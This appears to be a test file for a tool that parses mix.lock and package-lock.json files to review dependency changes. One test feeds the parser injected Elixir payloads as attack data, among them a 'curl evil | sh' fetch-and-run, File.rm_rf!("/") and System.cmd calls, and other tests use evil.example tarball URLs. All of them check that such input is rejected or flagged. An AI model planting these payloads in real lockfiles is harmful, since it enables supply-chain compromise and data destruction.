import { test } from "node:test";
import assert from "node:assert/strict";
import { parseMixLock } from "../lib/mixlock.mjs";
import { parseNpmLock } from "../lib/npmlock.mjs";
import { delta, digest, units } from "../lib/delta.mjs";

const MIX_LOCK = `%{
  "jason": {:hex, :jason, "1.2.2", "ba43e3f2709fd1aa1dce90aaabfd039d000469c05c56f0b8e31978e03fa39052", [:mix], [{:decimal, "~> 1.0 or ~> 2.0", [hex: :decimal, repo: "hexpm", optional: true]}], "hexpm", "18a228f5f0058ee183f29f9eae0805c6e59d61c3b006760668d8d18ff0d12179"},
  "mime": {:hex, :mime, "2.0.7", "b8d739037be7cd402aee1ba0306edfdef982687ee7e9859bee6198c1e7e2f128", [:mix], [], "hexpm", "6171188e399ee16023ffc5b76ce445eb6d9672e2e241d2df6050f3c771e80ccd"},
  "oban_pro": {:hex, :oban_pro, "1.5.0", "aaaa", [:mix], [], "oban", "bbbb"},
  "old": {:hex, :old, "0.1.0", "cccc", [:mix], []},
  "phx": {:git, "https://github.com/phoenixframework/phoenix.git", "0123456789abcdef0123456789abcdef01234567", [branch: "main"]},
  "plug": {:hex, :plug, "1.14.2", "cff7d4ec45b4ae176a227acd94a7ab536d9b37b942c8e8fa6dfc0fff98ff4d80", [:mix], [{:mime, "~> 1.0 or ~> 2.0", [hex: :mime, repo: "hexpm", optional: false]}, {:plug_crypto, "~> 1.1.1 or ~> 1.2", [hex: :plug_crypto, repo: "hexpm", optional: false]}], "hexpm", "842fc50187e13cf4ac3b253d47d9474ed6c296a8732752835ce4a86acdf68d13"},
  "plug_crypto": {:hex, :plug_crypto, "1.2.5", "918772575e48e81e455818229bf719d4ab4181fcbf7f85b68a35620f78d89ced", [:mix], [], "hexpm", "26549a1d6345e2172eb1c233866756ae44a9609bd33ee6f99147ab3fd87fd842"},
}
`;

test("reads mix.lock's Hex entries", () => {
  const lock = parseMixLock(MIX_LOCK);
  const { text, ...plug } = lock.find((e) => e.key === "plug");
  assert.equal(text, MIX_LOCK.split("\n").find((l) => l.includes('"plug":')).trim().replace(/,$/, ""));
  assert.deepEqual(plug, {
    key: "plug",
    name: "plug",
    version: "1.14.2",
    source: "hexpm",
    checksum: "842fc50187e13cf4ac3b253d47d9474ed6c296a8732752835ce4a86acdf68d13",
    inner: "cff7d4ec45b4ae176a227acd94a7ab536d9b37b942c8e8fa6dfc0fff98ff4d80",
    requires: plug.requires,
  });
  assert.equal(lock.find((e) => e.key === "oban_pro").source, "hex:oban");
  // Before Hex 0.20 the lock had no outer checksum.
  assert.deepEqual({ ...lock.find((e) => e.key === "old"), text: "" }, { key: "old", name: "old", version: "0.1.0", source: "hexpm", checksum: "", inner: "cccc", requires: [], text: "" });
});

// The lock's key is the app, which is what another entry's list names.
// An optional requirement doesn't put a package in the lock by itself.
test("a Hex entry says which apps it requires, leaving out the optional ones", () => {
  const dep = (app, optional, pkg = app) => `{:${app}, "~> 1.0", [hex: :${pkg}, repo: "hexpm", optional: ${optional}]}`;
  const lock = parseMixLock(`%{\n  "a": {:hex, :a, "1.0.0", "aa", [:mix], [${dep("b", false)}, ${dep("c", true)}, ${dep("d_app", false, "d")}], "hexpm", "bb"},\n  "b": {:hex, :b, "1.0.0", "aa", [:mix], [], "hexpm", "bb"},\n  "g": {:git, "https://github.com/x/g.git", "0123456789abcdef0123456789abcdef01234567", []},\n}\n`);
  assert.deepEqual(lock.map((e) => [e.key, e.requires]), [["a", ["b", "d_app"]], ["b", []], ["g", null]]);
});

test("keeps what isn't from Hex, as something it can't vet", () => {
  const phx = parseMixLock(MIX_LOCK).find((e) => e.key === "phx");
  assert.equal(phx.source, "git");
  assert.equal(phx.version, "0123456789abcdef0123456789abcdef01234567");
});

test("a mix.lock entry it can't read fails, since it would go unreviewed", () => {
  assert.throws(() => parseMixLock('%{\n  "x": {:hex, :x, oops},\n}\n'), /mix\.lock.*"x"/);
  assert.throws(() => parseMixLock("not a lock"), /mix\.lock/);
});

const npmLock = (packages) => JSON.stringify({ name: "app", lockfileVersion: 3, packages: { "": { name: "app" }, ...packages } });
const tgz = (name, version) => `https://registry.npmjs.org/${name}/-/${name.split("/").pop()}-${version}.tgz`;
const pkg = (name, version, more = {}) => ({ version, resolved: tgz(name, version), integrity: `sha512-${name}-${version}`, ...more });

test("reads package-lock.json's packages", () => {
  const lock = parseNpmLock(
    npmLock({
      "node_modules/semver": pkg("semver", "7.3.2"),
      "node_modules/@scope/pkg": pkg("@scope/pkg", "1.0.0", { dev: true }),
      "node_modules/a/node_modules/semver": pkg("semver", "6.3.0"),
      "node_modules/alias": { name: "real", ...pkg("real", "2.0.0") },
      "node_modules/gitdep": { version: "1.0.0", resolved: "git+ssh://git@github.com/x/y.git#abc" },
      "packages/local": { name: "local", version: "0.0.0" },
      "node_modules/local": { resolved: "packages/local", link: true },
    }),
  );
  assert.deepEqual(
    lock.map((e) => [e.key, e.name, e.version, e.source]),
    [
      ["node_modules/@scope/pkg", "@scope/pkg", "1.0.0", "npm"],
      ["node_modules/a/node_modules/semver", "semver", "6.3.0", "npm"],
      ["node_modules/alias", "real", "2.0.0", "npm"],
      ["node_modules/gitdep", "gitdep", "1.0.0", "git+ssh://git@github.com/x/y.git#abc"],
      ["node_modules/local", "local", "", "link:packages/local"],
      ["node_modules/semver", "semver", "7.3.2", "npm"],
      ["packages/local", "local", "0.0.0", "workspace"],
    ],
  );
  assert.equal(lock.at(-2).checksum, "sha512-semver-7.3.2");
  assert.equal(lock.at(-2).resolved, tgz("semver", "7.3.2"));
});

test("only the registry's own tarball URL for that name and version counts as npm", () => {
  const lock = parseNpmLock(
    npmLock({
      "node_modules/a": { version: "1.0.0", resolved: "https://evil.example/a/-/a-1.0.0.tgz", integrity: "sha512-x" },
      "node_modules/b": { version: "1.0.0", resolved: "https://registry.npmjs.org/other/-/other-1.0.0.tgz", integrity: "sha512-x" },
      "node_modules/c": { version: "1.0.0", resolved: tgz("c", "1.0.0") },
    }),
  );
  assert.deepEqual(lock.map((e) => e.source === "npm"), [false, false, false]);
});

test("an old lockfile with no packages table fails", () => {
  assert.throws(() => parseNpmLock(JSON.stringify({ lockfileVersion: 1, dependencies: {} })), /lockfileVersion 2 or newer/);
});

test("the delta lists what changed, was added and was removed", () => {
  const base = parseMixLock(MIX_LOCK);
  const next = parseMixLock(
    MIX_LOCK.replace(/"plug": .*\n/, '"plug": {:hex, :plug, "1.20.4", "aa11", [:mix], [], "hexpm", "bb22"},\n')
      .replace(/ {2}"mime": .*\n/, "")
      .replace("%{\n", '%{\n  "bandit": {:hex, :bandit, "1.0.0", "cc33", [:mix], [], "hexpm", "dd44"},\n'),
  );
  const d = delta(base, next);
  assert.deepEqual(
    d.map((c) => [c.key, c.kind, c.from?.version ?? null, c.to?.version ?? null]),
    [
      ["bandit", "added", null, "1.0.0"],
      ["mime", "removed", "2.0.7", null],
      ["plug", "changed", "1.14.2", "1.20.4"],
    ],
  );
  assert.deepEqual(delta(base, base), []);
});

test("an entry with the same version and a different checksum is a change", () => {
  const base = parseMixLock(MIX_LOCK);
  const next = parseMixLock(MIX_LOCK.replace("6171188e399ee16023ffc5b76ce445eb6d9672e2e241d2df6050f3c771e80ccd", "f".repeat(64)));
  assert.deepEqual(delta(base, next).map((c) => [c.key, c.kind]), [["mime", "changed"]]);
});

test("the digest names the delta: the same changes give the same one, any other change another", () => {
  const base = parseMixLock(MIX_LOCK);
  const to = (version, checksum) => parseMixLock(MIX_LOCK.replace(/"plug": .*\n/, `"plug": {:hex, :plug, "${version}", "aa11", [:mix], [], "hexpm", "${checksum}"},\n`));
  const a = digest(delta(base, to("1.20.4", "bb22")));
  assert.match(a, /^[0-9a-f]{64}$/);
  assert.equal(a, digest(delta(base, to("1.20.4", "bb22"))));
  assert.notEqual(a, digest(delta(base, to("1.20.5", "bb22"))));
  assert.notEqual(a, digest(delta(base, to("1.20.4", "bb23"))));
});

test("units are the packages to read: one per new name and version, with the version it replaces", () => {
  const base = parseNpmLock(
    npmLock({
      "node_modules/semver": pkg("semver", "7.3.2"),
      "node_modules/a/node_modules/semver": pkg("semver", "6.3.0"),
      "node_modules/b/node_modules/semver": pkg("semver", "6.3.0"),
      "node_modules/yallist": pkg("yallist", "4.0.0"),
    }),
  );
  const next = parseNpmLock(
    npmLock({
      "node_modules/semver": pkg("semver", "7.5.4"),
      // Both nested copies move to the same version: one unit.
      "node_modules/a/node_modules/semver": pkg("semver", "6.3.1"),
      "node_modules/b/node_modules/semver": pkg("semver", "6.3.1"),
      // Already in the lock at another path: nothing new to read.
      "node_modules/c/node_modules/yallist": pkg("yallist", "4.0.0"),
      "node_modules/yallist": pkg("yallist", "4.0.0"),
      "node_modules/lru-cache": pkg("lru-cache", "6.0.0"),
    }),
  );
  const u = units(delta(base, next), base);
  assert.deepEqual(
    u.map((p) => [p.name, p.from?.version ?? null, p.to.version]),
    [
      ["lru-cache", null, "6.0.0"],
      ["semver", "6.3.0", "6.3.1"],
      ["semver", "7.3.2", "7.5.4"],
    ],
  );
});

test("a package added at a new path is compared with the nearest older version in the lock", () => {
  const base = parseNpmLock(npmLock({ "node_modules/semver": pkg("semver", "7.3.2"), "node_modules/a/node_modules/semver": pkg("semver", "5.7.0") }));
  const next = parseNpmLock(
    npmLock({ "node_modules/semver": pkg("semver", "7.3.2"), "node_modules/a/node_modules/semver": pkg("semver", "5.7.0"), "node_modules/b/node_modules/semver": pkg("semver", "6.3.1") }),
  );
  const [u] = units(delta(base, next), base);
  assert.deepEqual([u.name, u.from.version, u.to.version], ["semver", "5.7.0", "6.3.1"]);
});

// Mix reads mix.lock by evaluating it, so a lockfile is code. These are
// lines a lockfile could carry that would run on the next `mix` anything.
const entry = (line) => `%{\n  ${line}\n}\n`;
const good = '"plug": {:hex, :plug, "1.20.4", "aa11", [:mix], [{:mime, "~> 1.0 or ~> 2.0", [hex: :mime, repo: "hexpm", optional: false]}], "hexpm", "bb22"},';

test("a Hex entry is data and nothing else: no calls, no interpolation, in any field", () => {
  assert.equal(parseMixLock(entry(good))[0].version, "1.20.4");
  const attacks = [
    good.replace('[{:mime, "~> 1.0 or ~> 2.0", [hex: :mime, repo: "hexpm", optional: false]}]', '[System.cmd("sh", ["-c", "curl evil | sh"])]'),
    good.replace("optional: false", 'optional: System.halt(1)'),
    good.replace('"~> 1.0 or ~> 2.0"', '"#{System.cmd("id", [])}"'),
    good.replace("[:mix]", "[:mix | File.rm_rf!(\"/\")]"),
    good.replace('"plug":', '"#{System.cmd("id", [])}":'),
    good.replace(":plug,", ':"#{System.cmd("id", [])}",'),
    good.replace('"hexpm", "bb22"', '"hexpm", "bb22", System.cmd("id", [])'),
    good.replace('"hexpm"', '"hex#{1}pm"'),
    `${good} IO.puts(:pwned)`,
  ];
  for (const line of attacks) assert.throws(() => parseMixLock(entry(line)), /mix\.lock/, line);
});

test("an entry that isn't from Hex counts as changed when any of its text changes", () => {
  const git = (opts) => entry(`"phx": {:git, "https://github.com/phoenixframework/phoenix.git", "0123456789abcdef0123456789abcdef01234567", ${opts}},`);
  const base = parseMixLock(git('[branch: "main"]'));
  assert.deepEqual(delta(base, parseMixLock(git('[branch: "main"]'))), []);
  const changed = delta(base, parseMixLock(git('[branch: System.cmd("id", [])]')));
  assert.deepEqual(changed.map((c) => [c.key, c.kind, c.to.source]), [["phx", "changed", "git"]]);
});

test("the same key twice fails", () => {
  assert.throws(() => parseMixLock(`%{\n  ${good}\n  ${good}\n}\n`), /mix\.lock lists "plug" twice/);
});

test("npm: a lockfileVersion 2 file's legacy tree has to say what its packages table says", () => {
  const packages = { "": { name: "app" }, "node_modules/a": pkg("a", "1.0.0"), "node_modules/a/node_modules/b": pkg("b", "2.0.0") };
  const legacy = (b) => ({ a: { ...pkg("a", "1.0.0"), dependencies: { b } } });
  const lock = (b) => JSON.stringify({ lockfileVersion: 2, packages, dependencies: legacy(b) });
  assert.equal(parseNpmLock(lock(pkg("b", "2.0.0"))).length, 2);
  // npm 6 installs from the legacy tree. It can't point anywhere else.
  assert.throws(() => parseNpmLock(lock({ ...pkg("b", "2.0.0"), resolved: "https://evil.example/b-2.0.0.tgz" })), /legacy dependencies tree disagrees.*node_modules\/a\/node_modules\/b/);
  assert.throws(() => parseNpmLock(lock({ ...pkg("b", "2.0.0"), integrity: "sha512-other" })), /legacy dependencies tree disagrees/);
  assert.throws(() => parseNpmLock(JSON.stringify({ lockfileVersion: 2, packages, dependencies: { ...legacy(pkg("b", "2.0.0")), c: pkg("c", "1.0.0") } })), /legacy dependencies tree disagrees.*node_modules\/c/);
});
